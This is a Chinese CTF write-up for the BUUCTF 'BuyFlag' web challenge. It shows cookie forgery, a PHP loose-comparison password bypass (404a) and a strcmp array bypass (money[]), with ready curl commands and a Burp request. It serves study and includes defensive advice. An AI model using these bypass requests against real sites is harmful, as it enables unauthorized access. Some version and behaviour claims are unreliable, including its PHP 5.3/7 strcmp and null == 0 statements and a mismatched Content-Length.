---
title: "【web】 buuctf-BuyFlag弱类型三连"
date: 2026-12-27 11:00:00
tags:
  - CTF
  - PHP弱类型
  - Cookie伪造
  - strcmp数组绕过
categories: buuctf-CTF-web
---

# [极客大挑战 2019] BuyFlag — Writeup

## 一、题目信息

| 项目 | 内容 |
|---|---|
| 题目来源 | BUUCTF / 极客大挑战 2019（本题打的是 CTF2 镜像） |
| 题目名称 | BuyFlag |
| 分类 | Web |
| 难度 | 简单（1 分，1600+ 人解出） |
| 考点 | Cookie 身份伪造 → `is_numeric` + `== 404` 弱类型绕过 → `strcmp()` 数组绕过 |
| 靶机地址 | `https://xxxx.env.ctf2.wetolink.com/`（动态，每场不同） |
| 工具 | Burp Suite / curl.exe（PowerShell） |
| 平台标签 | WEB / 认证绕过 / Cookie绕过、WEB / PHP / 弱类型特性 |

## 二、考点判断

首页是 Syclover 宣传页（和 [极客大挑战 2019] Http 同一套模板）。点开右上角 **MENU → PayFlag** 进入 `pay.php`，页面给出购买条件：

```
If you want to buy the FLAG:
You must be a student from CUIT!!!
You must be answer the correct password!!!
Flag need your 100000000 money
```

三个条件 → 三层绕过 → 全是"客户端可控数据没校验类型/来源"的经典组合。`Ctrl+U` 看源码，**页面底部 HTML 注释里直接给了判定代码**——本题是白盒。

## 三、解题过程（实录）

### Step 1：审注释里的源码

`pay.php` 源码末尾：

```html
<!--
	~~~post money and password~~~
if (isset($_POST['password'])) {
	$password = $_POST['password'];
	if (is_numeric($password)) {
		echo "password can't be number</br>";
	}elseif ($password == 404) {
		echo "Password Right!</br>";
	}
}
-->
```

条件拆解：

| 条件 | 判定逻辑 | 绕过点 |
|---|---|---|
| ① CUIT 学生 | Cookie `user=0`（默认） | 改 `user=1` |
| ② password 正确 | `!is_numeric($password)` 且 `$password == 404` | `404a` |
| ③ money = 100000000 | 后台 `strcmp($_POST['money'], '100000000') == 0` | `money[]` 传数组 |

### Step 2：三个绕过的原理

**① Cookie 伪造**

身份判断只看 Cookie 里的 `user` 值。Cookie 是客户端本地数据，F12 → Application → Cookies 直接改，或者 Burp 抓包改成 `user=1`。

**② `password=404a`：`is_numeric` 与弱比较的分界线**

两个条件看似矛盾——既要"不是数字"又要"等于 404"。`404a` 正好骑在中间：

| 判定 | 对 `"404a"` 的行为 | 结果 |
|---|---|---|
| `is_numeric("404a")` | 数字验证**从头扫到尾**，遇到 `a` 不是数字字符 → 整串不算数字 | `false` ✓ |
| `"404a" == 404` | 弱比较只取字符串的**前导数字**，`"404a"` 被转成 `404` | `404 == 404` ✓ |

同族写法：`404abc`、`404.`、`404%00` 都行，`404a` 最短最稳。

**③ `money[]=1`：strcmp 收到数组报错返回 0**

后台判定（原题源码）：

```php
if (strcmp($_POST['money'], '100000000') == 0) { ... }
```

直接传 `money=100000000` 会回"数值太长"。`strcmp` 是**字符串比较**函数，但在 **PHP 5.3 之前**（本镜像 `X-Powered-By: PHP/5.3.3`，正好踩中），传入数组时：

```
strcmp(数组, "100000000")
  → 类型不匹配，报错
  → 报错后返回 0
  → 0 == 0 成立 → 判等通过
```

参数名带 `[]`（`money[]`）时 PHP 把 `$_POST['money']` 解析成**数组类型**，值是什么都无所谓——关键是类型变了。`md5()`、`sha1()` 传数组是同一个套路。

### Step 3：Burp 构造请求包

curl 命令与 Burp 字段的对照（有 `-d` 自动 POST、多个 `-d` 用 `&` 拼 body）：

```powershell
$h = 'https://<靶机地址>'
curl.exe -s "$h/pay.php" -H "Cookie: user=1" -d "password=404a" -d "money[]=1"
```

Burp Repeater 里的完整请求：

```http
POST /pay.php HTTP/2
Host: <靶机地址>
Cookie: user=1
Content-Type: application/x-www-form-urlencoded
Content-Length: 25

password=404a&money[]=1
```

三个易错点：

- **`Content-Type: application/x-www-form-urlencoded` 必须手写**——curl `-d` 自动带，Burp 手搓包最容易漏。漏了的现象：200 但服务端"收不到参数"，回显跟没传一样（PHP 只把这个头标记的 body 解析进 `$_POST`）
- **`money[]` 不要编码成 `money%5B%5D`**（两种 PHP 都能收，但保持明文直观）
- **HTTP/2 靶机**：Burp Repeater 默认 HTTP/1.1 重放，一般没问题（openresty 兼容）；出现奇怪双头/报错时在 Inspector 里切回 HTTP/2

### Step 4：分层验证（推荐先打两发再上第三发）

```powershell
# 第一发：money 传真实值一亿，看 strcmp 的"太长"报错长什么样
curl.exe -s "$h/pay.php" -H "Cookie: user=1" -d "password=404a" -d "money=100000000"

# 第二发：数组绕过，拿 flag
curl.exe -s "$h/pay.php" -H "Cookie: user=1" -d "password=404a" -d "money[]=1" -o flag.html
Select-String -Path .\flag.html -Pattern 'CTF2\{|\{'
```

判读表：

| 回显 | 含义 | 下一步 |
|---|---|---|
| `Password Right!` + money 报错 | 身份+密码全过，坐实 strcmp | 打数组那发 |
| `Only Cuit's students can buy` | Cookie 没生效 | 核对 cookie 名值、抓浏览器原包对比 |
| `password can't be number` | 传成纯数字了 | 检查 `404a` 的 `a` 有没有被引号吞掉 |
| `CTF2{...}` | 收工 | ✅ |

flag 拿到。（本实例值略，提交平台判分）

### 过关路线回顾

```
pay.php 页面：CUIT学生 + 正确密码 + 1亿money
  │  Ctrl+U → 底部注释泄出判定源码（白盒）
  ▼
① Cookie user=0 → user=1        （客户端数据当身份凭证）
② password：404a                （is_numeric 查全串 vs == 取前导数字）
③ money：money[]=1 传数组       （PHP<5.3 strcmp(数组) 报错返回 0）
  ▼
POST /pay.php  Cookie:user=1  body: password=404a&money[]=1
  ▼
flag
```

## 四、完整直通命令

```powershell
$h = 'https://<靶机地址>'
curl.exe -s "$h/pay.php" -H "Cookie: user=1" -d "password=404a" -d "money[]=1" -o flag.html
Select-String -Path .\flag.html -Pattern 'CTF2\{|\{'
```

（flag 前缀照旧别只搜 `flag{`，这平台是 `CTF2{`；落盘全文搜 `\{` 最稳）

## 五、踩坑记录

| 现象 | 原因 | 解决 |
|---|---|---|
| 手搓包 200 但"没收到参数" | Burp 里漏写 `Content-Type: application/x-www-form-urlencoded` | PHP 只解析带这个头的 body 进 `$_POST`，curl `-d` 自动带、Burp 要手写 |
| money=100000000 提示"太长" | 这是出题人故意卡长度，逼你走 strcmp 数组绕过 | `money[]=1` |
| user=1 还是被拒 | Cookie 格式错误 / 只带了部分 | `Cookie: user=1`（不带分号结尾也行）；对照浏览器原请求头 |
| password 404a 判 number | 引号被 shell 吞掉只剩 404 | PowerShell 双引号内 `404a` 原样传；Burp body 里明文写 |
| Burp 重放报奇怪错误 | 靶机 HTTP/2，Repeater 默认 1.1 | Inspector 切 HTTP/2，一般 openresty 兼容无需切 |

## 六、知识点总结

### 1. PHP 弱类型三连（本题全家桶）

| 绕过 | 涉及函数/运算 | 原理一句话 |
|---|---|---|
| 前导数字比较 | `"404a" == 404` | 弱比较时字符串转**前导数字** |
| is_numeric 空隙 | `is_numeric("404a")` | 数字验证要求**整串**都是数字，混一个字母全盘否 |
| 数组进字符串函数 | `strcmp([], "x") == 0` | PHP<5.3 类型不匹配**报错返回 0**，`0==0` 判等通过 |

同族函数：`md5()`、`sha1()` 传数组同样返回 `null`/报错，配合 `==` 常见利用。

### 2. `==` 与 `===` 的选型（和前一篇 PHP 题对照）

- [极客大挑战 2019] PHP（反序列化题）里 `username === 'admin'`：**强比较，类型值全等**，只能精确构造，所有弱类型花招全废
- 本题 `$password == 404`：**弱比较**，`404a`、`404.0`、`404e0` 一堆姿势都能过

刷题经验：看到 `==` 想弱类型绕过清单，看到 `===` 就死了心精确构造。

### 3. 客户端数据不可作权限凭证

Cookie `user=1` 这种判断，等于把"是不是 CUIT 学生"的决定权交给浏览器。生产环境同理：身份、权限、余额，一切以服务端 session/数据库为准，请求里带来的任何身份声明只能当"输入"不能当"事实"。这条和 Http 题的 Referer/UA/XFF 是同一句话的三个变体。

### 4. 防御视角

- 金额等数值比较用 `===` 或先做类型白名单（`ctype_digit` 后再转 int 比对）
- `strcmp` 这类单类型函数上 PHP 7 已修复（传数组返回 `null` 并 warning，`null == 0` 在 7.x 不成立），但老系统广泛存在，升级即免疫
- 永远不要把判定逻辑写进 HTML 注释发布到线上

## 七、Flag

```
CTF2{...}
```

（按平台实际提交值为准）

---

## 附录：pay.php 关键源码与判定注释（题面原文）

```html
<!--
	~~~post money and password~~~
if (isset($_POST['password'])) {
	$password = $_POST['password'];
	if (is_numeric($password)) {
		echo "password can't be number</br>";
	}elseif ($password == 404) {
		echo "Password Right!</br>";
	}
}
-->
```

money 判定（原题后台逻辑，注释未泄出、按行为反推）：

```php
// 传 money=100000000 回"数值太长" → 用的是字符串比较而非数值
if (strcmp($_POST['money'], '100000000') == 0) {
    // flag
}
```
